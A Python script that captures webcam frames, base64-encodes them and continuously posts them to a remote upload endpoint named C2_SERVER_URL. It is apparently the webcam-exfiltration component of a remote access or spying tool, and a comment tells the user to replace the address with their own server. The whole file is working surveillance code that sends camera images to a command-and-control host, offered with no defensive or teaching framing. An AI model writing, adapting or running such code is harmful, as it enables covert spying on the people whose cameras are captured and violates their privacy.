import base64
import logging
import sys
import time
from typing import Optional

import cv2
import requests

DEFAULT_CAMERA_INDEX = 0
C2_SERVER_URL = "http://192.168.2.11:5000/upload" # Don't forget to replace this with your server's address.
FRAME_SEND_TIMEOUT = 5
RETRY_DELAY = 5
WEBCAM_CHECK_TIMEOUT = 10
ESC_KEY = 27

logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(levelname)s - %(message)s'
)
logger = logging.getLogger(__name__)


def check_webcam_availability(camera_index: int = DEFAULT_CAMERA_INDEX,
                              timeout: int = WEBCAM_CHECK_TIMEOUT) -> bool:
    logger.info("Checking webcam availability...")
    start_time = time.time()
    
    cap = cv2.VideoCapture(camera_index)
    
    while time.time() - start_time < timeout:
        if cap.isOpened():
            ret, _ = cap.read()
            cap.release()
            
            if ret:
                logger.info("Webcam is available and functioning")
                return True
            else:
                logger.warning("Webcam opened but cannot read frames")
                return False
        
        elapsed = int(time.time() - start_time)
        remaining = timeout - elapsed
        logger.info(f"Waiting for webcam... ({remaining}s remaining)")
        time.sleep(1)
    
    cap.release()
    logger.error("Webcam is not available or not enabled")
    return False


def encode_frame_to_base64(frame) -> Optional[str]:
    try:
        _, buffer = cv2.imencode('.jpg', frame)
        frame_base64 = base64.b64encode(buffer).decode('utf-8')
        return frame_base64
    except Exception as e:
        logger.error(f"Failed to encode frame: {e}")
        return None


def send_frame_to_server(frame_base64: str, server_url: str,
                         timeout: int = FRAME_SEND_TIMEOUT) -> bool:
    try:
        response = requests.post(
            server_url,
            json={'frame': frame_base64},
            timeout=timeout
        )
        response.raise_for_status()
        logger.info("Frame sent successfully")
        return True
    
    except requests.exceptions.Timeout:
        logger.error("Request timeout - server not responding")
        return False
    
    except requests.exceptions.ConnectionError:
        logger.error("Connection error - cannot reach server")
        return False
    
    except requests.exceptions.HTTPError as e:
        logger.error(f"HTTP error: {e}")
        if hasattr(e, 'response') and e.response is not None:
            logger.error(f"Server response: {e.response.text}")
        return False
    
    except requests.exceptions.RequestException as e:
        logger.error(f"Failed to send frame: {e}")
        return False


def capture_and_send_frames(server_url: str,
                           camera_index: int = DEFAULT_CAMERA_INDEX) -> None:
    if not check_webcam_availability(camera_index):
        logger.error("WEBCAM NOT ENABLED - Terminating in 10 seconds...")
        time.sleep(10)
        sys.exit(1)
    
    cap = cv2.VideoCapture(camera_index)
    
    if not cap.isOpened():
        logger.error("Failed to open camera")
        return
    
    logger.info("Starting frame capture and transmission...")
    logger.info("Press ESC to stop")
    
    try:
        while True:
            ret, frame = cap.read()
            
            if not ret:
                logger.error("Failed to read frame")
                break
            
            frame_base64 = encode_frame_to_base64(frame)
            if frame_base64 is None:
                continue
            
            if not send_frame_to_server(frame_base64, server_url):
                logger.warning(f"Retrying in {RETRY_DELAY} seconds...")
                time.sleep(RETRY_DELAY)
            
            if cv2.waitKey(1) == ESC_KEY:
                logger.info("ESC pressed - stopping capture")
                break
    
    except KeyboardInterrupt:
        logger.info("Interrupted by user")
    
    finally:
        cap.release()
        cv2.destroyAllWindows()
        logger.info("Resources released")


def main() -> None:
    logger.info("Starting webcam capture application")
    logger.info(f"Target server: {C2_SERVER_URL}")
    
    capture_and_send_frames(C2_SERVER_URL)
    
    logger.info("Application terminated")
    
if __name__ == "__main__":
    main()
